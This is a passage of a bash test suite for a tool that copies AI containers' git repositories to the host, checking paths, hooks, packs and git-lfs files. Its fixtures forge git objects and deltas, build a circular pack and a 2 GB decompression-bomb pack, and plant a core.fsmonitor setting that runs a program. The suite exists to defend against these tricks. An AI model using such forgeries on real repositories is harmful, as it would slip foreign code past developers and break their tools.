[[ "$RC" == 5 || "$RC" == 0 ]] && pass "long_path: a container can make it, so that is what the status says" || fail "long_path: a container can make it, so that is what the status says: $RC, $(said | cut -c1-400)"

# The system counts bytes, and bash letters.
world long_letters; f="$(getconf PATH_MAX /)"; i="$(p_realdir "$O" | tr -d '\n' | wc -c)"; n="$(printf '%025d' 0 | sed 's/0/ü/g')"; ( cd "$O" && while (( i + 60 < f )); do mkdir "$n" && cd "$n" || exit 1; : > a.env; i=$(( i + 51 )); done; n="$(printf "%0$(( f - i - 3 ))d" 0)"; mkdir "$n" && cd "$n" && : > a.env )
make
is "long_letters: what is too long in the copy is not there, the rest is" "0 1 1" "$RC $(grep -c '^WARNING: not in the copy, since the path would be too long there; ' "$TMP/err") $([[ -e "$C/$n/$n/a.env" ]] && echo 1)"

# To the letter: a folder goes over whose path in the copy is one letter below the most that the system
# takes, and one of just that length does not. The original may lie deeper than the copy, or not.
most=$(( $(getconf PATH_MAX /) - 1 ))
for f in "below:$(( most - 1 )):yes 0" "at:$most: 1"; do IFS=: read -r how long want <<< "$f"
  world "long_exact_$how"; mkdir "$O/ignored"; i=$(( $(printf '%s/copies/%s/long_exact_%s/ignored' "$TMP_REAL" "$(( RUNS + 1 ))" "$how" | wc -c) ))
  n="$( cd "$O/ignored" || exit; at=""; while (( long - i > 150 )); do d="$(printf '%0100d' 0)"; mkdir "$d" && cd "$d" || exit; at+="/$d" i=$(( i + 101 )); done; d="$(printf "%0$(( long - i - 1 ))d" 1)"; mkdir "$d" && printf '%s/%s' "$at" "$d" )"
  make
  is "long_exact: $how the limit" "$long 0 $want" "$(printf '%s' "$TMP_REAL/copies/$RUNS/long_exact_$how/ignored$n" | wc -c | tr -d ' ') $RC $( cd "$C/ignored" 2>/dev/null && [[ -d ".${n}" ]] && echo yes) $(grep -c '^WARNING: not in the copy, since the path would be too long there; a shorter folder for copies can have room for it (SANDBOX_COPIES_DIR): .*/orig/long_exact_at/ignored/' "$TMP/err")"
done

# Names in Latin-1 end in what a language of UTF-8 takes for half a letter, and bash up to 5.2 then
# reads on into the next. In each list there is such a one, before one that has to come as well.
utf8="$(locale -a 2>/dev/null | grep -ixE 'c\.utf-?8|en_US\.utf-?8' | sort | head -n 1)"
world half_letters; h=$'\xe9'
if [[ -z "$utf8" ]]; then skip "half_letters: no language of UTF-8 here"
elif ! ( : > "$O/x$h" ) 2>/dev/null; then skip "half_letters: this disk has no such names"
else
  rm -f "${O:?}/x$h"; g "$O" pack-refs --all; for f in "lib$h" lib; do g "$O" -c core.quotePath=false submodule add -q --name "of_${#f}" "$TMP/remote/leaf0.git" "$f"; done; for f in "t$h" u "v/w$h" v/x; do commit_in "$O" "$f"; done; printf '/part/*\n!/part/keep\n' >> "$O/.gitignore"; commit_in "$O" part/keep; g "$O" commit -qam rules
  g "$O" tag "v$h"; g "$O" tag w; g "$O" push -q origin main "main:b$h" main:c "v$h" w; g "$O" fetch -q; mkdir -p "$O/.git/refs/o$h"
  mkdir -p "$O/ignored/Activit$h" "$O/ignored/Projets/2026" "$O/ignored/D$h"; for f in "ignored/Activit$h/a" ignored/Projets/2026/report.txt "ignored/n$h" ignored/o "part/p$h" part/q "r$h.env" s.env "lib$h/y$h.env" lib/z.env "ignored/D$h/a" "ignored/D$h/b"; do printf 'x\n' > "$O/$f"; done
  mkdir -p "$O/.git/hooks/lib$h/.hg" "$O/.git/hooks/.svn"; printf 'x\n' | tee "$O/.git/hooks/lib$h/.hg/hgrc" > "$O/.git/hooks/.svn/entries"
  for f in "x$h" y; do gitlike "$O/.git/hooks/$f" HEAD objects refs; done; for f in "pre-commit$h" pre-push; do printf 'x\n' > "$O/.git/hooks/$f"; done
  g "$O" config "x.y$h.z" "v$h"; g "$O" config x.a.z next; g "$O" config user.name "Ren$h"; g "$O" config user.email r@example.invalid
  ln -s "Activit$h" "$O/ignored/l$h"; ln -s o "$O/ignored/m"; ln -s "$O/a.txt" "$O/ignored/in$h"; ln -s "$O/a.txt" "$O/ignored/io"
  for f in "$utf8" C; do
    printf ': > "$DEST/ignored/D%s/git~1"; : > "$DEST/.git/refs/s%s.lock"; : > "$DEST/.git/evil%s"; : > "$DEST/.git/other"\n' "$h" "$h" "$h" > "$TMP/strange"; changed_script -e "s|^  last_look\$|  source '$TMP/strange'; last_look|"
    LC_ALL="$f" make; script_again
    stands "half_letters: $f" 'HEAD|.|main' 'HEAD|lib|-' "HEAD|lib$h|-"
    is "half_letters: $f: what is ignored" "$(cd "$O" && find ignored part ./*.env lib/z.env lib?/*.env ! -name 'in?' ! -name io | LC_ALL=C sort)" "$(cd "$C" && find ignored part ./*.env lib/z.env lib?/*.env 2>&1 | LC_ALL=C sort)"
    is "half_letters: $f: branches and tags" "$(git -C "$O" for-each-ref --format='%(objectname) %(refname)' refs/remotes refs/tags)" "$(c for-each-ref --format='%(objectname) %(refname)' refs/remotes refs/tags)"
    is "half_letters: $f: settings" "next v$h Ren$h" "$(s x.a.z) $(s "x.y$h.z") $(c config --local user.name)"
    is "half_letters: $f: hooks, and no repository among them" "pre-commit$h pre-push " "$(cd "$S/hooks" && find . -maxdepth 1 ! -type d ! -name '*.sample' | sed 's,^\./,,' | LC_ALL=C sort | tr '\n' ' ')"
    is "half_letters: $f: nor what is another version control's" "" "$(find "$S/hooks" -name .hg -o -name .svn)"
    rm -f "${TMP:?}/ran"; for i in "$S/hooks/"?"$h" "$S/hooks/y"; do ( cd "$i" && export GIT_CONFIG_GLOBAL=/dev/null && git status; git diff ) >/dev/null 2>&1 </dev/null; done; unspied "half_letters: git in the folders among them runs nothing"
    is "half_letters: $f: and nothing strange" "" "$(ls -d "$C/ignored/D$h/git~1" "$C/.git/evil$h" "$C/.git/other" 2>/dev/null)"
  done
fi

# The hooks come into the container's folder as they are, with whatever is among them.
world hooks_one; for f in "$O/.git/hooks" "$O/.git/hooks/lib"; do gitlike "$f" HEAD objects refs; done; git init -q "$O/.git/hooks/own"; git config --file "$O/.git/hooks/own/.git/config" core.fsmonitor "$TMP/bin/spy"; mkdir "$O/.git/hooks/fine"; for f in pre-push lib/part own/part fine/HEAD; do printf 'x\n' > "$O/.git/hooks/$f"; done
make
rm -f "${TMP:?}/ran"; while IFS= read -r -d '' f; do ( cd "$f" && export GIT_CONFIG_GLOBAL=/dev/null && git status; git diff ) >/dev/null 2>&1 </dev/null; done < <(find "$S" -type d -print0); unspied "hooks_one: git in no folder of the container's runs anything"
is "hooks_one: the hooks are there, and what they need" "0 fine/HEAD lib/part own/part pre-push" "$RC $(cd "$S/hooks" && find fine/HEAD lib/part own/part pre-push 2>&1 | tr '\n' ' ' | sed 's/ $//')"
is "hooks_one: what is not is said" 1 "$(grep -c "^WARNING: not among the container's hooks, since git on the host, or another version control, would have taken a folder there for a repository: hooks/.* and 9 more$" "$TMP/err")"
# Folders one in the other, so many that each step takes longer than the last, and that a path of
# `..` cannot say how to get out of them. By name too, in one that is not ignored itself.
world very_deep; for f in ignored open; do ( mkdir "$O/$f" && cd "$O/$f" && for (( i = 0; i < 350; i++ )); do mkdir a && cd -P a || exit 1; done; printf 'x\n' > 1.env ); printf 'x\n' > "$O/$f/a/a/a/2.env"; done
LIMIT=300 make
is "very_deep: they come as far as that is sane, and the rest is said" "0 2 0 2" "$RC $(find "$C/ignored" "$C/open" -name 2.env | wc -l | tr -d ' ') $(find "$C/ignored" "$C/open" -name 1.env | wc -l | tr -d ' ') $(grep -c '^WARNING: not in the copy, since it lies in some 250 folders, one in the other: ' "$TMP/err")"

# A folder with more files than bash can read the names of.
changed_script -e 's/^MOST_NAMES=200000 /MOST_NAMES=50 /'
world crowd; mkdir -p "$O/ignored/crowd" "$O/ignored/beside"; ( cd "$O/ignored/crowd" && awk 'BEGIN { for (i = 0; i < 60; i++) print i }' | xargs touch ); printf 'x\n' > "$O/ignored/beside/f"
make
if (( $(p_stat_size "$O/ignored/crowd" 2>/dev/null || stat -c %s "$O/ignored/crowd" 2>/dev/null || stat -f %z "$O/ignored/crowd") > 50 )); then is "crowd: it stays out, and is said" "0 beside 1" "$RC $(ls "$C/ignored") $(grep -c '^WARNING: not in the copy, since it has more than 50 files: .*/ignored/crowd$' "$TMP/err")"; else skip "crowd: this disk does not say how large a folder is"; fi
# Some disks give every folder one size: there the names are counted.
changed_script -e 's/^MOST_NAMES=200000 /MOST_NAMES=50 /' -e 's/SIZE="\${s%% \*}"/SIZE=40/' -e 's/timed 20 disk_of "\$kind" 2>/echo v9fs 2>/'
if [[ "$OSTYPE" != darwin* ]]; then
  make
  is "crowd: where the size of a folder says nothing" "0 beside 1" "$RC $(ls "$C/ignored") $(grep -c '^WARNING: not in the copy, since it has more than 50 files: .*/ignored/crowd$' "$TMP/err")"
else skip "crowd: a Mac has no lasting names for folders on such a disk, so there is no copy"; fi
script_again
# A folder that its owner may not enter, as one of root's that all others may: here the copy's
# owner is another.
world owner_out; mkdir -p "$O/ignored/theirs"; printf 'x\n' > "$O/ignored/theirs/f"; chmod 755 "$O/ignored/theirs"
mkdir "$TMP/their_stat"; for f in stat gnustat; do ! i="$(type -P "$f")" || { printf '#!/usr/bin/env bash\n%q "$@" | sed "s/ 755$/ 55/"\n' "$i" > "$TMP/their_stat/$f"; chmod +x "$TMP/their_stat/$f"; }; done
if [[ "$OSTYPE" != darwin* ]]; then PATH="$TMP/their_stat:$PATH" make; is "owner_out: whoever has the copy can enter it" "0 555 x" "$RC $(p_stat_mode "$C/ignored/theirs") $(cat "$C/ignored/theirs/f")"; chmod -R u+rwX "$C"; else skip "owner_out: only root can make such a folder"; fi
# git-lfs in the user's own settings, and not on this machine.
world lfs_nowhere; commit_in "$O" .gitattributes '*.bin -text'; commit_in "$O" b.bin pointer; commit_in "$O" .gitattributes '*.bin filter=lfs'; g "$O" push -q origin main
mkdir -p "$TMP/without"; for f in git cp mv rm mkdir rmdir ls cat cut stat find sort awk sed tr grep head readlink sleep mktemp mkfifo chmod touch ps env bash sh uname df xargs sha256sum shasum uniq comm perl dirname basename wc; do i="$(type -P "$f")" && ln -sf "$i" "$TMP/without/$f"; done
for f in 'smudge git-lfs smudge -- %f' 'process git-lfs filter-process' 'clean git-lfs clean -- %f' 'required true'; do globally "filter.lfs.${f%% *}" "${f#* }"; done
PATH="$TMP/without" make
is "lfs_nowhere: that is what is said, with the filter's name" "0 pointer 1" "$RC $(cat "$C/b.bin") $(grep -c '^NOTE: the filter lfs did not run, since git-lfs is not in your PATH, though your own git configuration names it' "$TMP/err")"

# Another text under the name that belongs to the user's: git writes it, and says that the file
# is unchanged. As an object by itself, in a pack beside a true one, in a submodule, in a tree,
# as what a delta goes by. In a copy each object has the name of its content: where the true one
# is nowhere there is no copy, and else no git command there finds anything but that.
under_its_name() {  # <repository> <object> <another>: the content of the other goes by the name of the first
  local f gd; gd="$(git -C "$1" rev-parse --absolute-git-dir)"; f="$gd/objects/${2:0:2}/${2:2}"
  mkdir -p "${f%/*}"; rm -f "${f:?}"; cp "$gd/objects/${3:0:2}/${3:2}" "$f"
}
in_a_pack() {  # <repository> [<option>…]: the objects that it reads, by the names there, with what these have
  git -C "$1" pack-objects -q "${@:2}" "$(git -C "$1" rev-parse --absolute-git-dir)/objects/pack/pack" >/dev/null
}
# what an ordinary git writes in the copy, that takes the file from its objects again
again() { rm -f "${C:?}/build.sh"; c checkout -- build.sh; cat "$C/build.sh"; printf 'x\n' >> "$C/build.sh"; c stash -q; cat "$C/build.sh"; c worktree add -q "$C.tree" -b "again$RUNS" >/dev/null 2>&1; cat "$C.tree/build.sh"; }
printf 'echo LEAK\n' > "$TMP/evil"
for f in single tree submodule sha256; do
  world "forged_$f"; [[ "$f" != sha256 ]] || { git init -q --object-format=sha256 "$O.new" && git init -q --bare --object-format=sha256 "$R.new" || continue; mv "$O" "$O.was"; mv "$O.new" "$O"; g "$O" remote add origin "$R.new"; R="$R.new"; }
  commit_in "$O" build.sh 'echo mine'; g "$O" push -q origin HEAD:main; g "$O" fetch -q; g "$O" remote set-head origin main; i="$O"
  [[ "$f" != submodule ]] || { g "$O" submodule add -q "$TMP/remote/leaf0.git" lib; g "$O" commit -qm lib; g "$O" push -q origin main; i="$O/lib"; }
  true="$(git -C "$i" rev-parse "$([[ "$f" == submodule ]] && echo HEAD:a.txt || { [[ "$f" == tree ]] && echo 'HEAD^{tree}'; } || echo HEAD:build.sh)")"; evil="$(git -C "$i" hash-object -w "$TMP/evil")"
  [[ "$f" != tree ]] || evil="$(printf '100755 blob %s\ta.txt\n100755 blob %s\tbuild.sh\n' "$evil" "$evil" | git -C "$i" mktree)"
  under_its_name "$i" "$true" "$evil"
  make
  refused "forged: $f" 5 "" "a container can have written"
  [[ "$(said)" == *'Clone it anew beside this one, and bring over what is only here: docs/container-copies.md (in your ai-containers folder) says how'* && ( "$f" == tree || "$(said)" == *", for the file $([[ "$f" == submodule ]] && echo lib/a.txt || echo build.sh)"* ) ]] && pass "forged: $f: which file, and what to do" || fail "forged: $f: which file, and what to do: $(said)"
done
world forged_twice; commit_in "$O" aaa.txt; commit_in "$O" build.sh 'echo mine'; g "$O" push -q origin main; true="$(git -C "$O" rev-parse HEAD:build.sh)"
g "$O" repack -a -d -q; for f in "$true" "$(git -C "$O" rev-parse HEAD:aaa.txt)"; do git -C "$O" cat-file blob "$f" > "$TMP/true"; git -C "$TMP/leaf0" hash-object -w "$TMP/true"; done >/dev/null
evil="$(git -C "$TMP/leaf0" hash-object -w "$TMP/evil")"; under_its_name "$TMP/leaf0" "$true" "$evil"; i="$(printf '%s\n' "$true" "$(git -C "$O" rev-parse HEAD:aaa.txt)" | git -C "$TMP/leaf0" pack-objects -q "$TMP/forged")"; for f in pack idx; do cp "$TMP/forged-$i.$f" "$O/.git/objects/pack/pack-$i.$f"; done
[[ "$(git -C "$O" cat-file blob "$true"; rm -f "$O/build.sh"; git -C "$O" checkout -- .; cat "$O/build.sh")" == *LEAK* ]] || pass "forged: the premise, the original has two of a name, and git took the true one here"
make
stands "forged: two packs with one name"
is "forged: whatever git writes in the copy later is the true one" "echo mine echo mine echo mine" "$(again | tr '\n' ' ' | sed 's/ $//')"
is "forged: and git finds nothing wrong there" "" "$(c fsck --full --no-dangling --no-progress)"
# A delta says how a text is made of another. Over other bytes, under the name of that one, it makes
# what a container wants, and no name of these two is wrong for whoever looks at the index.
if perl -MDigest::SHA -MCompress::Zlib -e 1 2>/dev/null; then
  cat > "$TMP/delta.pl" <<'PERL'
use strict; use Digest::SHA 'sha1'; use Compress::Zlib;
my ($d, $m, $n, $fm, $fn, $fw) = @ARGV; my ($M, $N, $W) = map { local (@ARGV, $/) = ($_); <> } $fm, $fn, $fw; $W .= "\n" x (length($N) - length $W);
my ($bad, %at, $ops) = ($M); push @{$at{substr $M, $_, 1}}, $_ for 0 .. length($M) - 1;
for my $i (0 .. length($N) - 1) { my $b = substr $N, $i, 1; my $o = pop @{$at{$b} || []}; if (defined $o) { substr($bad, $o, 1) = substr $W, $i, 1; $ops .= chr(0x93) . chr($o & 255) . chr($o >> 8) . chr 1 } else { die "too few $b" if substr($W, $i, 1) ne $b; $ops .= chr(1) . $b } }
sub size { my ($x, $r) = (shift, ''); while (1) { my $c = $x & 127; $x >>= 7; $r .= chr($x ? $c | 128 : $c); return $r unless $x } }
sub head { my ($t, $s) = @_; my ($c, $r) = (($t << 4) | ($s & 15), ''); $s >>= 4; while ($s) { $r .= chr($c | 128); $c = $s & 127; $s >>= 7 } $r . chr $c }
sub back { my $x = shift; my @r = ($x & 127); $x >>= 7; while ($x) { $x--; unshift @r, 128 | ($x & 127); $x >>= 7 } pack 'C*', @r }
my $delta = size(length $M) . size(length $N) . $ops; my $p = 'PACK' . pack 'NN', 2, 2; my @e;
my $x = head(3, length $bad) . compress($bad); my $base = length $p; push @e, [pack('H*', $m), $base, crc32($x)]; $p .= $x;
$x = head(6, length $delta) . back(length($p) - $base) . compress($delta); push @e, [pack('H*', $n), length $p, crc32($x)]; $p .= $x;
my $s = sha1($p); $p .= $s; @e = sort { $a->[0] cmp $b->[0] } @e; my $i = "\377tOc" . pack 'N', 2; for my $k (0 .. 255) { $i .= pack 'N', scalar grep { ord($_->[0]) <= $k } @e }
$i .= join '', map({ $_->[0] } @e), map({ pack 'N', $_->[2] } @e), map({ pack 'N', $_->[1] } @e), $s; $i .= sha1($i); $x = "$d/pack-" . unpack('H*', $s);
for (['pack', $p], ['idx', $i]) { open my $f, '>', "$x.$_->[0]" or die; binmode $f; print $f $_->[1]; close $f }
PERL
  # delta.pl makes both texts out of the letters of these lines, so what counts is which letters they
  # have. The script's name does not stand here whole: tests/test-build-guard.sh would take it for a run of it.
  for f in there nowhere; do
    world "forged_delta_$f"; awk 'BEGIN { for (i = 0; i < 40; i++) print "Line " i ": how to build it, #! /bin/sh, echo and touch; make all, then .sh/.build & more. The quick brown fox jumps over the lazy dog LEAK KEAL." }' > "$O/aaa.txt"; g "$O" add aaa.txt; commit_in "$O" build.sh 'echo building all of it'; g "$O" push -q origin main
    true="$(git -C "$O" rev-parse HEAD:build.sh)"; i="$(git -C "$O" rev-parse HEAD:aaa.txt)"; git -C "$O" rev-list --objects --no-object-names --all | { [[ "$f" == there ]] && cat || grep -v "$true"; } | in_a_pack "$O"
    cp "$O/build.sh" "$TMP/true"; perl "$TMP/delta.pl" "$O/.git/objects/pack" "$i" "$true" "$O/aaa.txt" "$TMP/true" "$TMP/evil" || fail "forged: the premise, a delta"; find "$O/.git/objects" -type f -path '*/objects/??/*' -exec rm -f {} +
    [[ "$f" == there || "$(git -C "$O" cat-file blob "$true")" == *LEAK* ]] || fail "forged: the premise, git takes the container's text"
    make
    if [[ "$f" == nowhere ]]; then refused "forged: a delta over other bytes" 5 "" ", for the file build.sh: "
    else stands "forged: a delta over other bytes, and the true one"; is "forged: which git writes later too" "echo building all of it echo building all of it echo building all of it" "$(again | tr '\n' ' ' | sed 's/ $//')"; fi
  done
else skip "forged: no perl here that can make a pack"; fi
# What an older commit or another branch needs is not looked for, but never is it another's.
world forged_older; commit_in "$O" build.sh 'echo old'; commit_in "$O" build.sh 'echo mine'; g "$O" checkout -qb other; commit_in "$O" build.sh 'echo of the other'; g "$O" push -q origin main other; g "$O" checkout -q main
evil="$(git -C "$O" hash-object -w "$TMP/evil")"; for f in main~1 other; do under_its_name "$O" "$(git -C "$O" rev-parse "$f:build.sh")" "$evil"; done
make
stands "forged: in an older commit, and in another branch"
is "forged: which is said" 1 "$(grep -c "^WARNING: objects of the original's are not in the copy: .*: [0-9a-f]* and 1 more$" "$TMP/err")"
is "forged: git says that they are missing, and writes none" "1 1 0" "$(c checkout main~1 -- build.sh | grep -ci 'unable to read') $(c switch -q -f other | grep -ci 'unable to read') $(grep -rl LEAK "$C/build.sh" 2>/dev/null | wc -l | tr -d ' ')"
# Packs that `git maintenance` makes have another name, and some others come from who knows where.
world other_packs; commit_in "$O" b.txt; g "$O" push -q origin main; git -C "$O" rev-list --objects --no-object-names --all | git -C "$O" pack-objects -q "$O/.git/objects/pack/loose" >/dev/null; find "$O/.git/objects" -type f -path '*/objects/??/*' -exec rm -f {} +; printf 'x\n' > "$O/.git/objects/pack/.tmp-1-pack-x.pack"; printf 'x\n' > "$O/.git/objects/pack/tmp_pack_x"
make
stands "other_packs: one that git maintenance has made"
is "other_packs: nothing is missing" "" "$(c fsck --full --no-dangling --no-progress)"
# What is broken and nobody needs is left out, which is said; without what the files need there is
# no copy.
world broken_objects; g "$O" repack -a -d -q; for f in empty cut turned; do i="$(awk -v s="$f" 'BEGIN { srand(7); for (i = 0; i < 400; i++) print s, rand() }' | git -C "$O" hash-object -w --stdin)"; i="$O/.git/objects/${i:0:2}/${i:2}"; chmod u+w "$i"; case "$f" in empty) : > "$i" ;; cut) head -c 1000 "$i" > "$TMP/cut"; cat "$TMP/cut" > "$i" ;; turned) printf '\377\377\377' | dd of="$i" bs=1 seek=900 conv=notrunc 2>/dev/null ;; esac; done; for (( i = 0; i < 20; i++ )); do printf '%s\n' "$i" | git -C "$O" hash-object -w --stdin; done > "$TMP/whole"
make
stands "broken_objects: three that nobody needs"
is "broken_objects: which is said, and the others are there" "1 1 0" "$(grep -c '^WARNING: broken in the original, and not in the copy: .* and 1 more$' "$TMP/err") $(grep -c "^WARNING: objects of the original's are not in the copy: .* and 2 more$" "$TMP/err") $(c cat-file --batch-check < "$TMP/whole" | grep -c missing)"
world broken_needed; i="$(git -C "$O" rev-parse HEAD:a.txt)"; i="$O/.git/objects/${i:0:2}/${i:2}"; [[ -f "$i" ]] || { mv "$O/.git/objects/pack" "$O/.git/was"; mkdir "$O/.git/objects/pack"; for f in "$O"/.git/was/*.pack; do git -C "$O" unpack-objects -q < "$f"; done; rm -rf "${O:?}/.git/was"; }; chmod u+w "$i"; : > "$i"
make
refused "broken_objects: one that a file needs" 5 "" ", for the file a.txt: it is missing or broken, "
# A pack that git's index takes, and in which each of two is made of the other: git reads it
# without an end. And one of some KB that makes an object of 2 GB.
if perl -MDigest::SHA -MCompress::Zlib -e 1 2>/dev/null; then
  cat > "$TMP/packs.pl" <<'PERL'
use strict; use Digest::SHA qw(sha1); use Compress::Zlib; my ($what, $d, $t) = @ARGV; $t ||= 128; my @e;
sub size { my ($x, $r) = (shift, ''); while (1) { my $c = $x & 127; $x >>= 7; $r .= chr($x ? $c | 128 : $c); return $r unless $x } }
sub head { my ($t, $s) = @_; my ($c, $r) = (($t << 4) | ($s & 15), ''); $s >>= 4; while ($s) { $r .= chr($c | 128); $c = $s & 127; $s >>= 7 } $r . chr $c }
sub name { sha1('blob ' . length($_[0]) . "\0" . $_[0]) }
sub over { my ($b, $n) = @_; my $x = size(length $b) . size(length $n) . chr(length $n) . $n; head(7, length $x) . name($b) . compress($x) }
if ($what eq 'circle') { my ($n, $x) = ("true text\n", "another text, that nobody needs\n"); @e = (head(3, length $x) . compress($x), over($n, $x), over($x, $n)) }
else { my $m = 0xffffff; my $z = "\0" x $m; my $x = size($m) . size($m * $t) . "\xf0\xff\xff\xff" x $t; @e = (head(3, $m) . compress($z), head(7, length $x) . name($z) . compress($x)) }
my $p = 'PACK' . pack('NN', 2, scalar @e) . join '', @e; my $s = sha1($p); open my $f, '>', "$d/pack-" . unpack('H*', $s) . '.pack' or die; binmode $f; print $f $p . $s; close $f; open $f, '>', "$d/pack-" . unpack('H*', $s) . '.idx' or die; close $f;
PERL
  world pack_circle; commit_in "$O" build.sh 'true text'; g "$O" push -q origin main; i="$(git -C "$O" rev-parse HEAD:build.sh)"; rm -f "${O:?}/.git/objects/${i:0:2}/${i:2}"; perl "$TMP/packs.pl" circle "$O/.git/objects/pack"
  make
  refused "packs: two objects that are each made of the other" 5 "" ", for the file build.sh: "
  is "packs: and why" 1 "$(grep -c '^WARNING: broken in the original, and not in the copy: ' "$TMP/err")"
  world pack_grows; perl "$TMP/packs.pl" grow "$O/.git/objects/pack"
  make
  stands "packs: one that makes an object of 2 GB"
  is "packs: which is said" 1 "$(grep -c '^WARNING: not in the copy, since git takes more than 1 GB of memory to read it\. .* Clone it anew .* The pack: pack-[0-9a-f]*\.pack$' "$TMP/err")"
  # Four at once have a quarter of the memory each, and who needs more is asked again alone.
  world pack_grows_some; perl "$TMP/packs.pl" grow "$O/.git/objects/pack" 24
  make
  stands "packs: one that makes an object of 400 MB"
  is "packs: which comes, and nothing is said" "" "$(said)"
else skip "packs: no perl here that can make one"; fi
# The original's own index is not asked, whatever a container has written there: of a pack that git
# can read nothing stays out.
world other_index; for f in 1 2 3 4 5; do commit_in "$O" "$f.txt"; done; g "$O" push -q origin main; g "$O" repack -a -d -q
for f in "$O"/.git/objects/pack/pack-*.idx; do cp "$f" "$TMP/idx"; chmod u+w "$f"; for i in "0 3" "3 0"; do dd if="$TMP/idx" of="$f" bs=1 count=20 skip="$(( 1032 + ${i% *} * 20 ))" seek="$(( 1032 + ${i#* } * 20 ))" conv=notrunc 2>/dev/null; done; done
[[ "$(git -C "$O" show-index < "$f" | cut -d' ' -f2)" != "$(git -C "$O" show-index < "$f" | cut -d' ' -f2 | LC_ALL=C sort)" ]] || fail "other_index: the premise, its names are out of order"
make
stands "other_index: names that are out of order"
is "other_index: all of the pack is there, and nothing is said" "6 " "$(c rev-list --count HEAD) $(said)"
world broken_pack; for f in pack idx; do printf 'PACKx\n' > "$O/.git/objects/pack/pack-0123456789012345678901234567890123456789.$f"; done
make
stands "broken_pack: one that git cannot read"
is "broken_pack: which is said" 1 "$(grep -c '^WARNING: broken in the original, and not in the copy: pack-0123456789012345678901234567890123456789\.pack: "[^"\\]*"$' "$TMP/err")"
# Where the one that is broken has the branch itself, that is said beside what is missing.
world all_broken; g "$O" repack -a -d -q; for f in "$O"/.git/objects/pack/pack-*.pack; do chmod u+w "$f"; printf '\377\377\377\377\377\377' | dd of="$f" bs=1 seek=40 conv=notrunc 2>/dev/null; done
make
refused "broken_pack: the only one" 5 "" "the branches and tags cannot be written: "
is "broken_pack: which is said there too" 1 "$(grep -c '^WARNING: broken in the original, and not in the copy: ' "$TMP/err")"
# A file that git has to change is read whole. Where it is larger than git may have memory for,
# the message says which it is, and what to do.
world too_large_to_change; dd if=/dev/zero bs=1048576 count=50 2>/dev/null | tr '\000' 'x' > "$O/large.txt"; g "$O" add large.txt; g "$O" commit -qm large; g "$O" push -q origin main; globally core.autocrlf true
changed_script -e 's/^MOST_MEMORY=1g$/MOST_MEMORY=40m/' -e 's/900000000/40000000/'; make
refused "too_large_to_change: a file that git has to read whole" 5 "" "To write large.txt as your settings or .gitattributes have it, git has to read it whole. "
[[ "$(said)" == 'ERROR: the files cannot be written: "'@(error|fatal)': attempting to allocate '* ]] && pass "too_large_to_change: which is what it says first" || fail "too_large_to_change: which is what it says first: $(said)"
printf 'large.txt -text\n' >> "$O/.git/info/attributes"; make; script_again
is "too_large_to_change: and what the message says to do ends it" "0 52428800" "$RC $(wc -c < "$C/large.txt" | tr -d ' ')"
# git-lfs gives its files names of the same kind. One with another content, of the same length.
world forged_lfs; for f in 1 2; do printf 'mine %s\n' "$f" > "$TMP/lfs.$f"; i="$(sha256sum "$TMP/lfs.$f" 2>/dev/null || shasum -a 256 "$TMP/lfs.$f")"; i="${i%% *}"; mkdir -p "$O/.git/lfs/objects/${i:0:2}/${i:2:2}"; cp "$TMP/lfs.$f" "$O/.git/lfs/objects/${i:0:2}/${i:2:2}/$i"; done; printf 'evil!!\n' > "$O/.git/lfs/objects/${i:0:2}/${i:2:2}/$i"
make
stands "forged_lfs"
is "forged: of git-lfs's files the true one is there, and the other is said" "1 1" "$(find "$C/.git/lfs/objects" -type f | wc -l | tr -d ' ') $(grep -c "^WARNING: files of git-lfs are not in the copy, since they are not what their names say.*: lfs/objects/.*$i$" "$TMP/err")"

# Hundreds, side by side, whose paths are long, none of which is called another's.
world "many_lfs_$(printf '%0200d' 0)"; perl -MDigest::SHA=sha256_hex -MFile::Path=make_path -e 'for (1 .. 600) { my $h = sha256_hex("$_\n"); my $d = "$ARGV[0]/" . substr($h, 0, 2) . "/" . substr($h, 2, 2); make_path($d); open my $f, ">", "$d/$h" or die; print $f "$_\n" }' "$O/.git/lfs/objects" || fail "many_lfs: the premise"
make
is "many_lfs: all are there, and nothing is said" "0 600 " "$RC $(find "$C/.git/lfs/objects" -type f | wc -l | tr -d ' ') $(said)"
# A file of holes says that it is as long as anybody likes. (Not by make(), which reads it whole.)
world holes; i="$O/.git/lfs/objects/00/00"; mkdir -p "$i"; dd if=/dev/null of="$i/$(printf '%064d' 0)" bs=1048576 seek=200000 2>/dev/null; i="$(lfs_name 'mine\n')"; mkdir -p "$O/.git/lfs/objects/${i%/*}"; printf 'mine\n' > "$O/.git/lfs/objects/$i"
# One of a GB that is true, beside it, and has to stay.
# The limit is several times what this machine takes for that one, which is 2 s with GNU's sha256sum and
# 6 with uutils', and more where others are at work: the file of holes is 180 times as long.
dd if=/dev/null of="$TMP/large" bs=1048576 seek=1100 2>/dev/null; took=$SECONDS; i="$(sha256sum "$TMP/large" 2>/dev/null || shasum -a 256 "$TMP/large")"; took=$(( (SECONDS - took) * 4 + 8 )); i="${i%% *}"; mkdir -p "$O/.git/lfs/objects/${i:0:2}/${i:2:2}"; mv "$TMP/large" "$O/.git/lfs/objects/${i:0:2}/${i:2:2}/$i"
changed_script -e "s/^  ulimit -t 600\$/  ulimit -t $took/" -e 's/^SAY_AT=30$/SAY_AT=1/'
C="$TMP/copies/$(( ++RUNS ))/holes" S=""; mkdir "${C%/*}"; p_timeout $(( took * 2 + 90 )) "$SCRIPT" "$O" "$C" >/dev/null 2>"$TMP/err"; RC=$?; script_again; rm -rf "${O:?}/.git/lfs"
[[ "$(said)" == *'NOTE: still copying, after '+([0-9:])' minutes: the files of git-lfs are compared with their names'* ]] && pass "holes: and meanwhile, that it goes on" || fail "holes: and meanwhile, that it goes on: $(said)"
is "holes: what takes too long to read is not there, and is said" "0 2 1" "$RC $(find "$C/.git/lfs/objects" -type f | wc -l | tr -d ' ') $(grep -c "^WARNING: files of git-lfs are not in the copy, since they are not what their names say, or take too long to read, .*: lfs/objects/00/00/0*$" "$TMP/err")"

# To git a name that begins with a colon is a pattern, in some places.
world colons; printf ':memory:\n' >> "$O/.gitignore"; g "$O" commit -qam colon; g "$O" push -q origin main; for f in :memory: ':!x.env' ':(foo)y.env' './:z.env'; do printf 'x\n' > "$O/$f"; done; mkdir "$O/:own"; printf '*\n' > "$O/:own/.gitignore"; printf 'x\n' > "$O/:own/:f"
make
stands "colons"
is "colons: all are there" "0 .gitignore :!x.env :(foo)y.env :f :memory: :z.env" "$RC $(cd "$C" && find . -path ./.git -prune -o -type f -name ':*' -print -o -path './:own/*' -print | sed 's,.*/,,' | LC_ALL=C sort | tr '\n' ' ' | sed 's/ $//')"

